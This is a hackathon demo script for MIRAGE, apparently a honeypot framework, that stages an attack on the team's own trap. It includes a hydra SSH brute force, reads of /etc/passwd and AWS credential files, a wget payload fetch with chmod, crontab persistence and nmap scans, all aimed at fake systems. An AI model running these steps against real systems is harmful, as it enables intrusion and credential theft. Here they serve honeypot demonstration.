# DEMO_SCRIPT.md — Hack.IT@BVP 3.0 Final Round Demo
# Author: 4f4d
# Date: April 18, 2026
# Venue: BVCOE Campus, New Delhi

Total demo time: 8 minutes.
Judges care about: originality, working demo, real-world applicability, theme fit.

---

## Hardware setup (before judges arrive)

- Laptop A: runs MIRAGE (all Docker containers up, dashboard open in Chrome)
- Laptop B: the "attacker machine" (hydra and ssh installed)
- Both on the same WiFi network, or use localhost + second terminal
- Dashboard URL open: http://MIRAGE_IP:3000
- Telegram notifications visible on phone

Run this before starting:
```bash
# On MIRAGE machine — verify everything is up
make ps
make test-smoke
```

---

## Opening (0:00 – 0:45) — The problem

> "Every day, thousands of servers on the internet are probed by attackers.
> Most defenses tell you about an attack after it has succeeded.
> MIRAGE flips the model — instead of just detecting attacks, we trap
> attackers, study them, and generate actionable intelligence automatically."

Point at the dashboard (can be empty at this point).

> "This is MIRAGE — an AI-augmented adaptive honeypot framework.
> It presents a completely fake server to the internet. When an attacker
> connects, they don't get a real machine. They get our trap."

---

## Act 1: The attack begins (0:45 – 2:00)

On Laptop B (attacker machine), open a terminal. Make this terminal visible
to judges — use a large font, dark background.

```bash
# Show the "attacker" scanning and brute-forcing
hydra -l root -P tests/wordlist.txt ssh://MIRAGE_IP -t 4 -V
```

Point at the dashboard as it lights up with login.failed events in real time.

> "This is a brute-force attack — the attacker is trying thousands of passwords.
> Every attempt is logged and classified instantly. Watch the severity indicators."

After hydra reports a success:

> "Password found. The attacker thinks they're in."

---

## Act 2: Dormammu Protocol (2:00 – 4:30)

On Laptop B, SSH into the honeypot:

```bash
ssh root@MIRAGE_IP
# Enter one of the accepted passwords when prompted
```

Run these commands in sequence. Pause after each one — let judges watch
the dashboard update before you type the next:

```
whoami
# → root

id
# → uid=0(root) gid=0(root)

uname -a
# → Linux prod-server-01 5.15.0...

cat /etc/passwd
# → Shows fake passwd with multiple users

ls /root
# → .aws  .bash_history  .ssh  backup.tar.gz

cat /root/.aws/credentials
# → Shows fake AWS access key (CANARY TOKEN)

wget http://example.com/payload.sh
# → Shows fake download progress (SLOW — time dilation at work)

chmod +x payload.sh
# → (empty — succeeds silently)

crontab -e
# → Opens fake crontab
```

Point out while doing this:

> "Notice responses are getting slower — that's the Dormammu Protocol's time
> dilation. The longer the attacker stays, the more their automation slows down.
> They're burning time while we collect intelligence."

Point at the dashboard:

> "Every command is logged, classified, and scored in real time. We can already
> see this attacker is looking for persistence mechanisms — crontab is a
> persistence indicator."

### Bonus: Hydra Protocol — Ghost Network

If time permits, demonstrate the fake internal network the attacker sees:

```
ip addr
# → Shows 10.0.1.42/24 — the attacker sees an internal IP range

ping 10.0.1.10
# → PING db-primary.internal (10.0.1.10) — responds with fake RTT

nmap 10.0.1.0/24
# → Shows 15 ghost hosts up: gateway, db-primary, redis-cache, jenkins, gitlab...

nmap -sV 10.0.1.30
# → Shows Jenkins on port 8080, SSH on 22 — all fake

curl http://10.0.1.40
# → Returns fake GitLab login page HTML

arp -n
# → Full ARP table with deterministic MAC addresses for all ghost hosts
```

> "The attacker thinks they've pivoted into a corporate network with 15 servers — 
> databases, Jenkins, GitLab, Kubernetes nodes. None of it is real. 
> Every scan command they run is logged and profiled. This is the Hydra Protocol."

---

## Act 3: Canary token alert (4:30 – 5:15)

Still in the SSH session, point at the AWS credentials that appeared:

> "The attacker found what looks like AWS credentials. In the real world,
> they'd test these immediately."

On the MIRAGE machine (second terminal), simulate the canary firing:

```bash
curl -X POST http://localhost:8000/event \
  -H "Content-Type: application/json" \
  -d '{
    "event_id": "canary-demo-001",
    "session_id": "CURRENT_SESSION_ID",
    "timestamp": "'$(date -u +%Y-%m-%dT%H:%M:%SZ)'",
    "src_ip": "ATTACKER_IP",
    "event_type": "canary.triggered",
    "protocol": "canary",
    "severity": "critical",
    "command": "AWS key tested against real AWS API"
  }'
```

Hold up your phone showing the Telegram alert:

> "The canary fired. The moment those credentials were used — anywhere on the
> internet — we know. We have the attacker's IP, the session transcript,
> and now attribution data."

---

## Act 4: AI profile and incident report (5:15 – 7:00)

On the MIRAGE machine, open the report endpoint in a browser:
```
http://localhost:8000/report/CURRENT_SESSION_ID
```

Or show it from terminal:
```bash
make report SESSION_ID=CURRENT_SESSION_ID
```

Walk through the output:

> "After the session, our AI engine — running locally, no external API —
> analysed every command and produced this incident report automatically."

Point to key fields:
- `skill_level: script_kiddie` — > "Classified the attacker's sophistication"
- `goal: persistence` — > "Inferred their objective"
- `tools: [wget_download, persistence_cron, make_executable]` — > "Identified the tools"
- `recommended_actions` — > "Generated actionable defensive steps"
- `risk_score: 7.2` — > "Quantified the threat for compliance reporting"

### PDF Export (demo the killer feature)

Download the PDF report live:
```bash
curl -o report.pdf http://localhost:8000/report/CURRENT_SESSION_ID/pdf
open report.pdf   # Opens the professional PDF in the system viewer
```

Or navigate to the URL in the browser — it will download automatically.

> "This report can be exported as a professional PDF and submitted directly 
> as an incident disclosure — addressing Track 5 of this hackathon: automated 
> regulatory breach reporting. No manual work required."

---

## Act 5: Theme alignment (7:00 – 8:00)

Close the terminal. Return to the architecture slide or README.

> "MIRAGE addresses four of your nine listed tracks simultaneously:"

Tick them off:
1. **Track 4 — Real-Time Breach Detection**: live event stream, instant severity scoring
2. **Track 5 — Automated Regulatory Reporting**: AI-generated incident reports on demand
3. **Track 6 — Sensitive Data Protection**: the honeypot protects real systems by diverting attacks
4. **Track 8 — Trust Score Modelling**: threat score is a quantifiable trust signal for IPs

> "It's deployable in 10 minutes on any Ubuntu server. It's built on
> open standards — Docker, Python, JSON logs — so any SOC team can
> extend it. And the Dormammu Protocol is an original contribution:
> no existing honeypot framework traps attackers in a feedback loop
> and wastes their time while profiling them."

> "Thank you."

---

## Fallback if something breaks

**Docker containers down**: `make up` takes ~30 seconds. Talk about architecture
while it restarts.

**Dashboard not loading**: Use `curl http://localhost:8000/events` in terminal —
shows the same data as JSON. Say "the dashboard is a frontend layer — the
intelligence pipeline is what matters."

**SSH session behaves unexpectedly**: Have a pre-recorded terminal session
(asciinema or screen recording) as backup.

**Ollama/AI profile fails**: The rule-based classifier still produces a report.
Say "the AI layer is an enhancement — the core detection works without it."

**No Telegram token configured**: Show the GET /report endpoint directly.
Say "alerts can be configured for any webhook — email, Slack, PagerDuty."

---

## Wordlist for demo (save as tests/wordlist.txt)

```
admin
password
123456
root
toor
raspberry
letmein
qwerty
1234
pass
```
